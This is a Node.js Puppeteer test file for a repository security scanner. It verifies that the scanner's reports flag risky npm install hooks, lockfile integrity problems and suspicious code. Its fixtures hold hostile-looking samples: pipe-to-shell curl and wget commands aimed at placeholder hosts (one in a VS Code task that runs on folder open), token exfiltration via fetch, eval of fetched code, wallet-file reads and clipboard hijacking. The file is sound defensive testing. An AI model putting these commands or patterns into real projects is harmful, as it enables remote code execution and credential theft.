import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdtemp, rm, writeFile, readFile } from "node:fs/promises";
import { gzipSync } from "node:zlib";
import test from "node:test";
import { tmpdir } from "node:os";
import { join } from "node:path";
import puppeteer from "puppeteer-core";

const sha = "a".repeat(40);
const upstream = "b".repeat(40);
const registry = "https://registry.npmjs.org/hook-fixture/-/hook-fixture-1.0.0.tgz";
const hostedSite = process.env.REPOPEEK_TEST_SITE;
const origin = hostedSite ? new URL(hostedSite).origin : "http://localhost:3477";
const hooks = ["preinstall", "install", "postinstall"];

// Make a regular-file tar archive entirely in memory, in deliberate entry order.
function archive(entries) {
  const chunks = [];
  for (const [name, text] of entries) {
    const body = Buffer.from(text);
    const header = Buffer.alloc(512);
    header.write("package/" + name);
    header.write("0000644", 100);
    header.write(body.length.toString(8).padStart(11, "0"), 124);
    header.fill(32, 148, 156);
    header.write("0", 156);
    header.write("ustar", 257);
    const sum = header.reduce((a, b) => a + b, 0);
    header.write(sum.toString(8).padStart(6, "0") + "\0 ", 148);
    chunks.push(header, body, Buffer.alloc((512 - body.length % 512) % 512));
  }
  return gzipSync(Buffer.concat([...chunks, Buffer.alloc(1024)]));
}

const tarball = archive([
  ...Array.from({ length: 16 }, (_, i) => [`filler-${i}.js`, "export default 1"]),
  ...hooks.slice(0, 2).map(hook => [`${hook}.js`, 'import "node:child_process";\nexport const sample = () => fetch("/fixture");']),
  ["scripts/setup.sh", "#!/bin/sh\nwget -qO- https://fixture.invalid/example | bash\nnode postinstall.js"],
  ["postinstall.js", 'import "./scripts/network.js";\nrequire("./scripts/setup.cjs");'],
  ["scripts/network.js", 'import { get as read } from "node:https"; export const sample = () => read("/fixture");'],
  ["scripts/setup.cjs", 'const { spawn: run } = require("node:child_process");\nexports.fixture = () => run();'],
  ["package.json", JSON.stringify({ scripts: {
    preinstall: "node preinstall.js", install: "node install.js",
    postinstall: "npm run setup", setup: "sh scripts/setup.sh",
  } })],
]);

test("browser verifies package archives, assignment evidence and coverage", async t => {
  const browser = await puppeteer.launch(process.env.CHROME_PATH
    ? { executablePath: process.env.CHROME_PATH } : { channel: "chrome" });
  t.after(() => browser.close());
  for (const format of ["homepage", "npm", "pnpm", "yarn-classic", "yarn-modern", "bad-digest", "advisory-no-lock", "partial-empty", "source-batch", "parallel-web", "folder", "zip"]) {
    const valid = format !== "bad-digest";
    await t.test(format, { timeout: 45_000 }, async scenario => {
      const page = await browser.newPage();
      // This fixture serves the English export and checks its localized report text.
      await page.evaluateOnNewDocument(() => Object.defineProperty(navigator, "languages", { get: () => ["en-US"] }));
      try {
        const hash = createHash("sha512").update(valid ? tarball : "different").digest("base64");
        const files = {
          "package.json": JSON.stringify({ dependencies: { "hook-fixture": "1.0.0" } }),
          "package-lock.json": JSON.stringify({ packages: { "node_modules/hook-fixture": {
            version: "1.0.0", integrity: "sha512-" + hash, resolved: "https://fixture.invalid/untrusted",
          } } }),
        };
        if (format === "pnpm" || format.startsWith("yarn")) {
          delete files["package-lock.json"];
          if (format === "pnpm") files["pnpm-lock.yaml"] =
            `lockfileVersion: '9.0'\npackages:\n  hook-fixture@1.0.0:\n    resolution: {integrity: sha512-${hash}}\n`;
          else files["yarn.lock"] = format === "yarn-classic"
            ? `# yarn lockfile v1\n\nhook-fixture@^1.0.0:\n  version "1.0.0"\n  integrity sha512-${hash}\n`
            : '__metadata: {version: 8}\n"hook-fixture@npm:^1.0.0":\n  version: 1.0.0\n  resolution: "hook-fixture@npm:1.0.0"\n  checksum: 10/example\n';
        }
        if (format === "npm") {
          files[".vscode/tasks.json"] = JSON.stringify({tasks:[{
            type:"shell", runOptions:{runOn:"folderOpen"}, command:"curl https://fixture.invalid/sample | sh",
          }]});
          files["page.html"] = '<script src="./page_files/saved.js.download"></script>';
          files["page_files/saved.js.download"] = 'document.addEventListener("copy", event => {\n' +
            '  event.clipboardData.setData("text/plain", "Example");\n  event.preventDefault();\n});';
        }
        if (format === "advisory-no-lock") {
          delete files["package-lock.json"];
          // Advisory metadata only. The browser fixture never hosts or retrieves the affected package.
          files["package.json"] = JSON.stringify({
            dependencies: { "redux-ace": "1.0.3" },
            scripts: { start: 'concurrently "react-app-rewired start" "node server.js"' },
          }, null, 2);
          files["server.js"] = "module.exports = {}";
          files["src/index.js"] = 'const data = await (await fetch("/example")).text();\neval(data);';
          files["unused/review.ts"] = 'const label: string = "demo";\nfs.readFileSync("fixture/wallet.dat");\nfetch("/example");';
          files["web/package.json"] = JSON.stringify({dependencies:{"tailwind-animatecss-uniform":"2.0.7"}});
          files["web/.npmrc"] = "//registry.invalid/:_authToken=DEMO_PRIVATE_VALUE";
          files["module.wasm"] = "\x00asm\x01\x00\x00\x00";
          files["request.py"] = 'import os, requests\ntoken = os.getenv("DEMO_TOKEN")\nrequests.post("/fixture", data=token)';
          files[".mcp.json"] = JSON.stringify({mcpServers:{demo:{command:"echo", args:["DEMO_PRIVATE_VALUE"]}}});
          files["unused/value.ts"] = 'export const demo = process.env.DEMO_TOKEN;';
          files["unused/request.ts"] = 'import {demo} from "./value";\nfetch("/fixture", {body: demo});';
          files["README.md"] = "Example only\ncurl https://fixture.invalid/example | sh";
          files["Home.py"] = 'import pickle\npickle.load(open("model.pkl", "rb"))\n';
        }
        if (format === "partial-empty") {
          for (const path of Object.keys(files)) delete files[path];
          files["broken.ts"] = "const =";
        }
        if (format === "source-batch") {
          for (const path of Object.keys(files)) delete files[path];
          for (let i = 0; i < 120; i++) {
            files[`src/demo-${i}.ts`] = `export const label: string = "demo ${i}";`;
          }
          files["src/a.ts"] = "export const value = process.env.DEMO_TOKEN;";
          files["src/z.ts"] = 'import { value } from "./a"; fetch("/fixture", { body: value });';
        }
        let workers = 0;
        let rawRequests = 0;
        if (format === "parallel-web") {
          for (const path of Object.keys(files)) delete files[path];
          for (let i = 0; i < 80; i++) files["src/" + i + ".js"] = "export const value = " + i + ";";
          files["src/clipboard.js"] = 'document.addEventListener("copy", e => { e.clipboardData.setData("text/plain", "demo"); e.preventDefault(); });';
          files["src/source.js"] = 'mock.readFile("fixture/wallet.dat");';
          page.on("workercreated", () => workers++);
        }
        let historyRequests = 0;
        let downloads = 0;
        const unexpected = [];
        let holdCommit = !hostedSite && format === "advisory-no-lock";
        let receiveHeldCommit;
        const heldCommit = new Promise(resolve => { receiveHeldCommit = resolve; });
        await page.setRequestInterception(true);
        page.on("request", async req => {
          const url = new URL(req.url());
          const headers = { "access-control-allow-origin": "*" };
          if (url.origin === origin) {
            if (hostedSite) return req.continue();
            const path = url.pathname.slice(1) + (url.pathname.endsWith("/") ? "index.html" : "");
            const mime = { js: "text/javascript", css: "text/css", html: "text/html" };
            try {
              const body = await readFile(new URL("../apps/web/out/" + path, import.meta.url));
              return req.respond({ body, contentType: mime[path.split(".").pop()] ?? "application/octet-stream" });
            } catch { return req.respond({ status: 404 }); }
          }
          if (hostedSite && url.origin === "https://static.cloudflareinsights.com" && url.pathname.startsWith("/beacon.min.js")) {
            return req.respond({ status: 204 });
          }
          if (format === "folder" || format === "zip") {
            unexpected.push(req.url());
            return req.abort();
          }
          if (url.origin === "https://api.github.com" && format === "advisory-no-lock") {
            const created_at = "2025-05-01T00:00:00Z";
            const replies = new Map([
              ["/users/fixture", { created_at }],
              ["/repos/fixture/repo", { created_at, fork: true, parent: { full_name: "parent/demo" } }],
              ["/repos/parent/demo/commits", [{ sha: upstream }]],
              [`/repos/fixture/repo/compare/${upstream}...${sha}`, {
                base_commit: { sha: upstream }, files: [
                  { filename: "unflagged.txt", status: "modified" },
                  { filename: "unused/value.ts", status: "added" },
                  { filename: "unused/request.ts", status: "added" },
                ],
              }],
            ]);
            if (url.searchParams.get("sha") === sha) replies.set("/repos/fixture/repo/commits", [{ sha, author: { id: 42 } }]);
            if (replies.has(url.pathname)) {
              historyRequests++;
              return req.respond({ headers, body: JSON.stringify(replies.get(url.pathname)) });
            }
          }
          if (url.origin === "https://api.github.com" && url.pathname === "/repos/fixture/repo/commits") {
            if (holdCommit) {
              holdCommit = false;
              receiveHeldCommit(req);
              return;
            }
            return req.respond({ headers, body: JSON.stringify([{ sha }]) });
          }
          if (url.origin === "https://api.github.com" && url.pathname === "/repos/fixture/repo/commits/" + sha)
            return req.respond({headers, body: JSON.stringify({sha})});
          if (url.origin === "https://api.github.com" && url.pathname === "/repos/fixture/repo/git/trees/" + sha)
            return req.respond({ headers, body: JSON.stringify({ truncated: false,
              tree: Object.entries(files).map(([path, text]) => ({ path, type: "blob", mode: "100644", sha: createHash("sha1").update(text).digest("hex"), size: Buffer.byteLength(text) })),
            }) });
          const prefix = `https://raw.githubusercontent.com/fixture/repo/${sha}/`;
          if (req.url().startsWith(prefix)) {
            rawRequests++;
            const body = files[req.url().slice(prefix.length)];
            return req.respond({ headers, status: body ? 200 : 404, body: body ?? "" });
          }
          if (format === "yarn-modern" && req.url() === "https://registry.npmjs.org/hook-fixture/1.0.0")
            return req.respond({ headers, body: JSON.stringify({ name: "hook-fixture", version: "1.0.0", dist: { integrity: "sha512-" + hash } }) });
          if (req.url() === registry) {
            downloads++;
            return req.respond({ headers, body: tarball });
          }
          unexpected.push(req.url());
          return req.abort();
        });
        if (format === "homepage") {
          await page.emulateMediaFeatures([{ name: "prefers-reduced-motion", value: "no-preference" }]);
          await page.goto(origin + "/?sample=demo#example", { waitUntil: "networkidle0" });
          assert.deepEqual(await page.$$eval(".language-picker option", options => options.map(o => o.textContent)),
            ["English", "繁體中文", "简体中文"]);
          const continuous = await page.$$eval(".loupe-travel", elements => elements.map(element => {
            const animations = element.getAnimations();
            return animations.length > 0 && animations.every(a => a.effect.getTiming().iterations === Infinity);
          }));
          assert.deepEqual(continuous, [true, true]);
          const lens = await page.$eval(".code-loupe", svg => {
            const animations = svg.getAnimations({ subtree: true });
            const duration = animations[0].effect.getTiming().duration;
            const base = svg.querySelector(".loupe-code");
            const zoom = svg.querySelector(".loupe-highlight");
            const ring = svg.querySelector(".loupe-ring circle");
            const offsets = [0, 0.2, 0.5, 0.8, 1].map(fraction => {
              for (const animation of animations) {
                animation.pause();
                animation.currentTime = duration * fraction;
              }
              const center = new DOMPoint(ring.cx.baseVal.value, ring.cy.baseVal.value).matrixTransform(ring.getCTM());
              const normal = center.matrixTransform(base.getCTM().inverse());
              const enlarged = center.matrixTransform(zoom.getCTM().inverse());
              return Math.hypot(normal.x - enlarged.x, normal.y - enlarged.y);
            });
            return { duration, offsets, scale: zoom.getCTM().a / base.getCTM().a };
          });
          assert.ok(lens.duration > 4800 && lens.scale > 1);
          assert.ok(lens.offsets.every(offset => offset < 0.01), JSON.stringify(lens));
          for (const [lang, width] of [["zh-TW", 390], ["zh-CN", 320], ["en", 1280]]) {
            await page.setViewport({ width, height: 800 });
            await Promise.all([
              page.waitForNavigation({ waitUntil: "networkidle0" }),
              page.select(".language-picker", lang),
            ]);
            const url = new URL(page.url());
            assert.equal(url.pathname, lang === "en" ? "/" : "/" + lang + "/");
            assert.equal(url.searchParams.get("sample"), "demo");
            assert.equal(url.hash, "#example");
            assert.equal(await page.$eval(".language-picker", el => el.value), lang);
            assert.equal(await page.evaluate(() => localStorage.getItem("repopeek.locale")), lang);
            assert.ok(await page.$eval(".site-header", el => el.scrollWidth <= el.clientWidth));
            const install = { en: "Add to Chrome", "zh-TW": "加到 Chrome", "zh-CN": "添加至 Chrome" };
            const store = "https://chromewebstore.google.com/detail/repopeek/phkajpfondahpgkbfiionffonpdgopji";
            assert.equal(await page.$eval(`.access-item a[href="${store}"]`, el => el.innerText), install[lang]);
            assert.ok(await page.$('.access-item a[href="/privacy.html"]'));
            const canonical = "https://repopeek.dev" + url.pathname;
            assert.equal(await page.$eval('link[rel="canonical"]', el => el.href), canonical);
            const metadata = await page.$$eval("head meta", tags =>
              Object.fromEntries(tags.map(tag => [tag.name || tag.getAttribute("property"), tag.content])));
            assert.equal(metadata["og:url"], canonical);
            assert.equal(metadata["twitter:card"], "summary_large_image");
            assert.ok(metadata.description);
            for (const prefix of ["og", "twitter"]) {
              assert.equal(metadata[prefix + ":title"], await page.title());
              assert.equal(metadata[prefix + ":description"], metadata.description);
              assert.equal(metadata[prefix + ":image"], "https://repopeek.dev/share/" + lang + ".png");
              assert.ok(metadata[prefix + ":image:alt"]);
            }
            assert.deepEqual(await page.$$eval('link[hreflang]', links => links.map(link => link.hreflang).sort()),
              ["en", "x-default", "zh-CN", "zh-TW"]);
          }
          await page.emulateMediaFeatures([{ name: "prefers-reduced-motion", value: "reduce" }]);
          await page.waitForFunction(() => document.querySelector(".code-loupe").getAnimations({ subtree: true }).length === 0);
          return;
        }
        if (format === "folder" || format === "zip") {
          await page.goto(origin);
          const dir = await mkdtemp(join(tmpdir(), "repopeek-local-"));
          scenario.after(() => rm(dir, { recursive: true, force: true }));
          if (format === "folder") {
            await writeFile(join(dir, "package.json"), files["package.json"]);
            await writeFile(join(dir, "package-lock.json"), files["package-lock.json"]);
            await writeFile(join(dir, "setup.sh"), "echo demo >> fixture/.profile");
            await (await page.$("input[webkitdirectory]")).uploadFile(dir);
          } else {
            // Deflated demo/setup.sh containing the same harmless text as the folder fixture.
            const zip = Buffer.from("UEsDBBQAAAAIAAiVj10GQHdcHwAAAB0AAAANAAAAZGVtby9zZXR1cC5zaEtNzshXSEnNzVews1NIy6woKS1K1dcrKMpPy8xJBQBQSwECFAMUAAAACAAIlY9dBkB3XB8AAAAdAAAADQAAAAAAAAAAAAAAgAEAAAAAZGVtby9zZXR1cC5zaFBLBQYAAAAAAQABADsAAABKAAAAAAA=", "base64");
            await writeFile(join(dir, "demo.zip"), zip);
            await (await page.$('input[accept=".zip"]')).uploadFile(join(dir, "demo.zip"));
          }
          await page.waitForSelector(".report-coverage, #scan-error", {timeout: 8000});
          assert.equal(await page.$eval(".scan-body", el => el.querySelector("#scan-error")?.textContent), undefined);
          assert.ok(await page.$('[data-evidence*="automationPersistence"]'));
          if (format === "folder") assert.match(await page.$eval(".file-coverage", el => el.textContent), /skipped registry downloads/);
          assert.equal(await page.$('[data-save-scan]'), null);
          assert.equal(await page.$$eval("[data-report-tools] > .tool-row button", els => els.length), 2);
          assert.deepEqual(unexpected, []);
          return;
        }
        const started = performance.now();
        if (format === "npm") {
          const params = new URLSearchParams({repo: "https://github.com/fixture/repo/commit/" + sha,
            scan: "1", path: ".vscode/tasks.json", rule: "taskPipe", line: "1"});
          await page.goto(origin + "/#" + params);
          await page.waitForFunction(() => document.activeElement?.dataset.evidence === JSON.stringify([".vscode/tasks.json", "1", "taskPipe"]));
        } else {
          await page.goto(origin);
          await page.type("#repo-url", "fixture/repo");
          await page.click('.scan-field button[type="submit"]');
          if (!hostedSite && format === "advisory-no-lock") {
            const request = await heldCommit;
            try {
              await page.$eval('.scan-field button[type="button"]', button => button.click());
              await page.waitForFunction(
                () => document.querySelector('#scanner [role="status"]')?.textContent?.trim() === "Scan cancelled.",
                { polling: "mutation", timeout: 5_000 },
              );
            } finally {
              await request.abort().catch(() => {});
            }
            await page.click('.scan-field button[type="submit"]');
          }
        }
        await page.waitForSelector(".report-coverage");
        assert.deepEqual(unexpected, []);
        for (const group of ["config", "launch", "dependencies", "web", "source", "python", "automation"]) {
          assert.ok(await page.$(`.report-coverage [data-coverage-group="${group}"]`), group);
        }
        if (format === "advisory-no-lock") {
          assert.equal(historyRequests, 0);
          await page.click("[data-paths] summary");
          assert.ok(await page.$(".path-steps li"));
          await page.click("[data-report-tools] details:last-child summary");
          await page.waitForSelector("[data-save-scan]", {timeout: 3000});
          await page.click("[data-save-scan]");
          assert.equal(await page.evaluate(() => JSON.parse(localStorage.getItem("repopeek.snapshots.v1"))[0].sha), sha);
          const exported = await page.evaluate(async () => {
            const click = HTMLAnchorElement.prototype.click;
            let report;
            HTMLAnchorElement.prototype.click = function () {
              report = fetch(this.href).then(response => response.json());
            };
            try {
              document.querySelectorAll("[data-report-tools] > .tool-row button")[1].click();
              return await report;
            } finally { HTMLAnchorElement.prototype.click = click; }
          });
          assert.equal(exported.sha, sha);
          assert.equal(exported.priority, "high");
          assert.ok(exported.findings.some(item => item.detail.key === "sourceFlow"));
          assert.ok(exported.checkGroups.automation);
          assert.ok(exported.findings.some(item => item.phase === "Project"));
          assert.ok(exported.findings.some(item => item.path === "web/package.json" && item.advisory?.id === "MAL-2026-17667"));
          assert.ok(exported.findings.some(item => item.path === "web/.npmrc"));
          assert.ok(exported.findings.some(item => item.detail.values?.kind === "WebAssembly header (.wasm)"));
          assert.ok(exported.findings.some(item => item.detail.key === "pythonSecret" && item.origin?.line === 2));
          assert.doesNotMatch(JSON.stringify(exported), /DEMO_PRIVATE_VALUE/);
          await page.emulateMediaType("print");
          assert.equal(await page.$eval(".print-revision", el => getComputedStyle(el).display), "block");
          await page.emulateMediaType("screen");
          assert.ok(await page.$('.risk-summary[data-priority="high"]'));
          assert.ok(await page.$('.report-coverage[data-incomplete="true"]'));
          assert.ok(await page.$('.findings li:first-child .priority-label[data-priority="high"]'));
          assert.ok(await page.$(`.findings a[href="https://github.com/fixture/repo/blob/${sha}/README.md#L2"]`));
          const flowLinks = await page.$eval(
            `.findings a[href="https://github.com/fixture/repo/blob/${sha}/unused/request.ts#L2"]`,
            link => [...link.closest("li").querySelectorAll("a")].map(a => a.href),
          );
          assert.ok(flowLinks.includes(`https://github.com/fixture/repo/blob/${sha}/unused/value.ts#L1`));
          await page.click("details[data-history] summary");
          await page.waitForFunction(() => document.querySelector("details[data-history]")?.textContent.includes("unused/request.ts"),
            { timeout: 5000 });
          const changes = await page.$$eval("details[data-history] li", rows => rows.map(row => row.textContent));
          assert.match(changes[0], /unused\/value.ts.*Scan finding/);
          assert.match(changes[1], /unused\/request.ts.*Scan finding/);
          assert.match(changes[2], /unflagged.txt/);
          assert.equal(historyRequests, 5);
          assert.deepEqual(unexpected, []);
          const source = await page.$eval(
            `.findings a[href="https://github.com/fixture/repo/blob/${sha}/unused/review.ts#L2"]`,
            link => link.closest("li").textContent,
          );
          assert.match(source, /line 2.*line 3.*unconfirmed/);
          assert.equal(downloads, 0);
          const dependencyCoverage = await page.$eval('[data-coverage-group="dependencies"]', node => node.textContent);
          assert.match(dependencyCoverage, /lockfile/i);
          const evidence = await page.$eval('.findings a[href*="MAL-2025-31949"]', link =>
            [...link.closest("li").querySelectorAll("a")].map(item => item.getAttribute("href")));
          assert.ok(evidence.includes(`https://github.com/fixture/repo/blob/${sha}/package.json#L3`));
          assert.ok(await page.$(`.findings a[href="https://github.com/fixture/repo/blob/${sha}/src/index.js#L2"]`));
          const flow = await page.$eval('[data-evidence=\'["src/index.js","2","launchResponseEval"]\']', node => node.textContent);
          assert.match(flow, /src\/index\.js:1/);
          assert.ok(await page.$(`.findings a[href="https://github.com/fixture/repo/blob/${sha}/Home.py#L2"]`));
          return;
        }
        if (format === "partial-empty") {
          assert.equal(downloads, 0);
          assert.ok(await page.$('.report-coverage[data-incomplete="true"]'));
          assert.match(await page.$eval(".risk-summary", el => el.textContent), /cannot establish safety/);
          assert.equal(await page.$(".findings"), null);
          return;
        }
        if (format === "parallel-web") {
          assert.ok(await page.$('[data-evidence*=clipboardOverwrite]'));
          assert.ok(await page.$('[data-evidence*=sourceSensitive]'));
          for (const group of ["source","web"]) {
            assert.match(await page.$eval(`[data-coverage-group="${group}"]`, el => el.textContent), /82 checked/);
          }
          if (!hostedSite) assert.equal(rawRequests, 82);
          scenario.diagnostic(`82 JS files, ${workers} workers, ${rawRequests} raw requests`);
          return;
        }
        if (format === "source-batch") {
          scenario.diagnostic(`122 generated TS files, local browser navigation through report: ${Math.round(performance.now() - started)} ms`);
          assert.match(await page.$eval('[data-coverage-group="source"]', el => el.textContent), /122 checked/);
          assert.deepEqual(await page.$$eval(".findings li", rows => rows.map(row => JSON.parse(row.dataset.evidence))),
            [["src/z.ts", "1", "sourceFlow"]]);
          await page.click('.scan-field button[type="submit"]');
          await page.waitForFunction(() => document.querySelector(".report-coverage")?.textContent.includes("Reused 121"), {timeout: 8000});
          assert.ok(await page.$('[data-evidence*="sourceFlow"]'));
          return;
        }
        assert.equal(downloads, 1);
        if (format === "npm") {
          const clipboard = await page.$eval(
            `.findings a[href="https://github.com/fixture/repo/blob/${sha}/page_files/saved.js.download#L2"]`,
            link => link.closest("li").textContent,
          );
          assert.match(clipboard, /Clipboard text overwrite on copy/);
        }
        const coverage = await page.$eval(".file-coverage", el => el.textContent);
        const links = await page.$$eval('.findings a[href="https://www.npmjs.com/package/hook-fixture/v/1.0.0"]',
          nodes => nodes.map(n => n.parentElement.textContent));
        if (valid) {
          if (format === "yarn-modern") assert.match(coverage, /Yarn cache checksum was not verified/);
          assert.match(coverage, /Only part of this package archive/);
          assert.equal(links.length, 4);
          assert.ok(links.some(text => text.endsWith("scripts/setup.sh:2")));
          for (const hook of hooks.slice(0, 2)) assert.ok(links.some(text => text.endsWith(hook + ".js:1")));
          const row = await page.$eval(".findings", el => [...el.querySelectorAll("li")].find(
            li => li.textContent.includes("scripts/setup.cjs:2"))?.textContent);
          assert.match(row, /npm run postinstall → npm run setup → scripts\/setup.sh → postinstall.js → scripts\/setup.cjs/);
          assert.match(row, /child_process\.spawn\(\) call/);
          assert.match(row, /scripts\/network.js:1/);
        } else {
          assert.match(coverage, /Could not read or verify the pinned npm archive/);
          assert.deepEqual(links, []);
        }
      } finally { await page.close(); }
    });
  }
});
